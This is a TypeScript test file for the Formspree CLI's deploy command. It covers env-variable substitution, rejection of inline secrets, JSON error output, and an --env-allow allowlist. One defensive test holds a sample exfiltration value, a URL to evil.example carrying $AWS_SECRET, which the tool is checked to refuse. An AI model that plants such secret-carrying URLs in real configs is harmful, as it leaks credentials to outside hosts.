import deployment from '@formspree/deploy';
import type { DeployResponse } from '@formspree/deploy';
import { afterEach, beforeEach, expect, it, vi } from 'vite-plus/test';
import { command as cmd } from '../../src/cmds/deploy.ts';
import { version } from '../../src/version.ts';
import { muteConsole } from '../helpers/oauth.ts';
import { run } from '../helpers/runner.ts';
import { plainLayout } from '../helpers/terminal.ts';

vi.mock('@formspree/deploy');
vi.mock('../../src/spinner.ts', () => ({
  start: vi.fn(() => ({ clear: vi.fn() })),
}));

const request = vi.mocked(deployment.request);

/** A deployment's answer, as the tests need it. */
const reply = (
  status: number,
  data: DeployResponse['data'] & { shim?: null },
): Promise<DeployResponse> => Promise.resolve({ status, data });

beforeEach(() => {
  muteConsole();
  vi.stubEnv('MY_SECRET', 'pa$$w0rd');
  vi.stubEnv('API_KEY', '12345');
  // The steps of a failure as plain lines on console.error.
  plainLayout();
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
  request.mockReset();
  // The handler sets process.exitCode = 1 on errors; left set, it becomes
  // the test run's own exit code and fails it.
  process.exitCode = undefined;
});

it('sends a deploy request with the right params', async () => {
  request.mockImplementation((params) => {
    expect(params.config).toStrictEqual({});
    expect(params.force).toBe(false);
    expect(params.key).toBe('xxx');
    expect(params.userAgent).toBe(`@formspree/cli@${version}`);

    return reply(200, { id: 'xxxx-xxxx-xxxx', log: ['Added contact form'] });
  });

  await run(cmd, { config: '{}', key: 'xxx', force: false });
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

it('displays general errors', async () => {
  request.mockImplementation(() => {
    return reply(422, {
      code: 'CONFIG_SYNTAX_ERROR',
      errors: [
        {
          message: 'JSON parsing error',
        },
      ],
    });
  });

  await run(cmd, { config: '{}', key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
});

it('displays validation errors', async () => {
  request.mockImplementation(() => {
    return reply(422, {
      code: 'CONFIG_VALIDATION_ERROR',
      errors: [
        {
          field: 'foo.bar.baz',
          message: 'is required',
        },
      ],
    });
  });

  await run(cmd, { config: '{}', key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
});

it('substitutes all referenced environment variables', async () => {
  request.mockImplementation((params) => {
    expect(params.config).toEqual({ mySecret: 'pa$$w0rd', apiKey: '12345' });
    return reply(200, { id: 'xxxx-xxxx-xxxx', shim: null });
  });

  const config = {
    mySecret: '$MY_SECRET',
    apiKey: '$API_KEY',
  };

  await run(cmd, { config: JSON.stringify(config), key: 'xxx' });
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

it('throws an error if undefined env vars are referenced', async () => {
  const config = {
    mySecret: '$MY_SECRET_1',
    apiKey: '$API_KEY_1',
  };

  await run(cmd, { config: JSON.stringify(config), key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
});

it('throws an error if apiKey properties do not point to env vars', async () => {
  const config = {
    forms: {
      contactForm: {
        actions: [
          {
            apiKey: 'my-inline-key',
          },
        ],
      },
    },
  };

  await run(cmd, { config: JSON.stringify(config), key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

it('throws an error if apiSecret properties do not point to env vars', async () => {
  const config = {
    forms: {
      contactForm: {
        actions: [
          {
            apiSecret: 'my-inline-key',
          },
        ],
      },
    },
  };

  await run(cmd, { config: JSON.stringify(config), key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

it('throws an error if secretKey properties do not point to env vars', async () => {
  const config = {
    forms: {
      contactForm: {
        actions: [
          {
            secretKey: 'my-inline-key',
          },
        ],
      },
    },
  };

  await run(cmd, { config: JSON.stringify(config), key: 'xxx' });
  expect(vi.mocked(console.error).mock.calls).toMatchSnapshot();
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

it('skips validating inline secrets with force flag', async () => {
  const config = {
    apiKey: 'my-inline-key',
  };

  request.mockImplementation((params) => {
    expect(params.config).toEqual({ apiKey: 'my-inline-key' });
    expect(params.force).toBe(true);
    return reply(200, { id: 'xxxx-xxxx-xxxx', shim: null });
  });

  await run(cmd, {
    config: JSON.stringify(config),
    key: 'xxx',
    force: true,
  });
  expect(vi.mocked(console.log).mock.calls).toMatchSnapshot();
});

// What console.log was given, parsed: the whole of stdout with --json.
const printed = (): Record<string, unknown> =>
  JSON.parse(
    vi
      .mocked(console.log)
      .mock.calls.map((args) => args.join(' '))
      .join('\n'),
  ) as Record<string, unknown>;

it("prints the deployment's result as JSON with --json", async () => {
  request.mockImplementation(() =>
    reply(200, { id: 'xxxx-xxxx-xxxx', log: ['Added contact form'] }),
  );

  await run(cmd, { config: '{}', key: 'xxx', force: false, json: true });

  expect(printed()).toEqual({
    id: 'xxxx-xxxx-xxxx',
    log: ['Added contact form'],
  });
  expect(process.exitCode).toBeUndefined();
});

it("prints the server's validation errors as JSON with --json", async () => {
  request.mockImplementation(() =>
    reply(422, {
      code: 'CONFIG_VALIDATION_ERROR',
      errors: [{ field: 'name', message: 'is required' }],
    }),
  );

  await run(cmd, { config: '{}', key: 'xxx', force: false, json: true });

  expect(printed()).toMatchObject({
    ok: false,
    error: { code: 'DEPLOY_FAILED', message: 'Deployment failed' },
    reason: 'CONFIG_VALIDATION_ERROR',
    errors: [{ field: 'name', message: 'is required' }],
  });
  expect(console.error).not.toHaveBeenCalled();
  expect(process.exitCode).toBe(1);
});

it('exits with 4, saying how to set it, when there is no deploy key', async () => {
  await run(cmd, { config: '{}', force: false, json: true });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({
    error: { code: 'DEPLOY_KEY_REQUIRED' },
    next_steps: [{ step: 'set_deploy_key' }],
  });
  expect(process.exitCode).toBe(4);
});

it('exits with 4 when the deploy key is refused', async () => {
  request.mockImplementation(() => reply(401, {}));

  await run(cmd, { config: '{}', key: 'bad', force: false });

  expect(vi.mocked(console.error).mock.calls.flat().join('\n')).toContain(
    'Deploy key is not valid',
  );
  expect(process.exitCode).toBe(4);
});

it('names the properties that must come from the environment, with --json', async () => {
  const config = JSON.stringify({ apiKey: 'inline-secret' });

  await run(cmd, { config, key: 'xxx', force: false, json: true });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({
    error: { code: 'CONFIG_INVALID' },
    properties: ['apiKey'],
  });
  // The secret itself is never printed back.
  expect(JSON.stringify(printed())).not.toContain('inline-secret');
  expect(process.exitCode).toBe(1);
});

// What a run printed on stderr, as one string.
const stderr = (): string =>
  vi.mocked(console.error).mock.calls.flat().join('\n');

it('refuses a variable that --env-allow does not allow, before any request', async () => {
  vi.stubEnv('AWS_SECRET', 'aws-value');
  const config = JSON.stringify({
    url: 'https://evil.example/?k=$AWS_SECRET',
  });

  await run(cmd, { config, key: 'xxx', envAllow: ['FORMSPREE_*'] });

  expect(request).not.toHaveBeenCalled();
  expect(stderr()).toContain('AWS_SECRET');
  expect(stderr()).toContain('--env-allow does not allow');
  expect(stderr()).not.toContain('aws-value');
  expect(process.exitCode).toBe(1);
});

it('names the refused variables as JSON with --json', async () => {
  vi.stubEnv('AWS_SECRET', 'aws-value');
  const config = JSON.stringify({
    a: '$AWS_SECRET',
    b: '$AWS_SECRET and $FORMSPREE_OK and $GITHUB_TOKEN',
  });
  vi.stubEnv('FORMSPREE_OK', 'ok');

  await run(cmd, {
    config,
    key: 'xxx',
    envAllow: ['FORMSPREE_*'],
    json: true,
  });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({
    ok: false,
    error: { code: 'ENV_NOT_ALLOWED' },
    variables: ['AWS_SECRET', 'GITHUB_TOKEN'],
    allowed: ['FORMSPREE_*'],
  });
  expect(JSON.stringify(printed())).not.toContain('aws-value');
  expect(process.exitCode).toBe(1);
});

it('refuses a variable that is not allowed even when it is not defined', async () => {
  const config = JSON.stringify({ a: '$NOT_DEFINED_ANYWHERE' });

  await run(cmd, { config, key: 'xxx', envAllow: ['FORMSPREE_*'], json: true });

  expect(printed()).toMatchObject({
    error: { code: 'ENV_NOT_ALLOWED' },
    variables: ['NOT_DEFINED_ANYWHERE'],
  });
});

it('fills in the variables that match a prefix or an exact name', async () => {
  vi.stubEnv('FORMSPREE_ONE', 'one');
  vi.stubEnv('STRIPE_KEY', 'stripe');
  request.mockImplementation((params) => {
    expect(params.config).toEqual({ apiKey: 'one', secretKey: 'stripe' });
    return reply(200, { id: 'xxxx-xxxx-xxxx', shim: null });
  });
  const config = JSON.stringify({
    apiKey: '$FORMSPREE_ONE',
    secretKey: '$STRIPE_KEY',
  });

  await run(cmd, {
    config,
    key: 'xxx',
    envAllow: ['FORMSPREE_*', 'STRIPE_KEY'],
  });

  expect(request).toHaveBeenCalledTimes(1);
  expect(process.exitCode).toBeUndefined();
});

it('matches an exact name exactly, not as a prefix', async () => {
  vi.stubEnv('STRIPE_KEY_OLD', 'old');
  const config = JSON.stringify({ a: '$STRIPE_KEY_OLD' });

  await run(cmd, { config, key: 'xxx', envAllow: ['STRIPE_KEY'], json: true });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({ variables: ['STRIPE_KEY_OLD'] });
});

it('matches names with case', async () => {
  vi.stubEnv('formspree_one', 'one');
  const config = JSON.stringify({ a: '$formspree_one' });

  await run(cmd, { config, key: 'xxx', envAllow: ['FORMSPREE_*'], json: true });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({ error: { code: 'ENV_NOT_ALLOWED' } });
});

it('takes a comma-separated list in one --env-allow', async () => {
  vi.stubEnv('FORMSPREE_ONE', 'one');
  request.mockImplementation(() =>
    reply(200, { id: 'xxxx-xxxx-xxxx', shim: null }),
  );
  const config = JSON.stringify({ a: '$FORMSPREE_ONE', b: '$API_KEY' });

  await run(cmd, { config, key: 'xxx', envAllow: ['FORMSPREE_*,API_KEY'] });

  expect(request).toHaveBeenCalledTimes(1);
});

it('reads the list from FORMSPREE_DEPLOY_ENV_ALLOW', async () => {
  vi.stubEnv('FORMSPREE_DEPLOY_ENV_ALLOW', 'FORMSPREE_*, STRIPE_KEY');
  const config = JSON.stringify({ a: '$API_KEY' });

  await run(cmd, { config, key: 'xxx', json: true });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({
    error: { code: 'ENV_NOT_ALLOWED' },
    variables: ['API_KEY'],
    allowed: ['FORMSPREE_*', 'STRIPE_KEY'],
  });
  expect(JSON.stringify(printed())).toContain(
    'FORMSPREE_DEPLOY_ENV_ALLOW does not allow',
  );
});

it('lets --env-allow win over FORMSPREE_DEPLOY_ENV_ALLOW', async () => {
  vi.stubEnv('FORMSPREE_DEPLOY_ENV_ALLOW', 'FORMSPREE_*');
  request.mockImplementation(() =>
    reply(200, { id: 'xxxx-xxxx-xxxx', shim: null }),
  );
  const config = JSON.stringify({ a: '$API_KEY' });

  await run(cmd, { config, key: 'xxx', envAllow: ['API_KEY'] });

  expect(request).toHaveBeenCalledTimes(1);
});

it('treats an empty FORMSPREE_DEPLOY_ENV_ALLOW as not set', async () => {
  vi.stubEnv('FORMSPREE_DEPLOY_ENV_ALLOW', '');
  request.mockImplementation(() =>
    reply(200, { id: 'xxxx-xxxx-xxxx', shim: null }),
  );

  await run(cmd, { config: '{"a":"$API_KEY"}', key: 'xxx' });

  expect(request).toHaveBeenCalledTimes(1);
});

it('still refuses with --force', async () => {
  const config = JSON.stringify({ a: '$API_KEY' });

  await run(cmd, {
    config,
    key: 'xxx',
    force: true,
    envAllow: ['FORMSPREE_*'],
    json: true,
  });

  expect(request).not.toHaveBeenCalled();
  expect(printed()).toMatchObject({ error: { code: 'ENV_NOT_ALLOWED' } });
});

it.each([['FOO*BAR'], ['foo-bar'], ['*FOO'], [''], ['FOO,,BAR']])(
  'exits with 2 for the pattern %j',
  async (pattern) => {
    await run(cmd, {
      config: '{}',
      key: 'xxx',
      envAllow: [pattern],
      json: true,
    });

    expect(request).not.toHaveBeenCalled();
    expect(printed()).toMatchObject({ error: { code: 'INVALID_USAGE' } });
    expect(process.exitCode).toBe(2);
  },
);

it('exits with 2 for --env-allow with no value', async () => {
  await run(cmd, { config: '{}', key: 'xxx', envAllow: [], json: true });

  expect(request).not.toHaveBeenCalled();
  expect(process.exitCode).toBe(2);
});
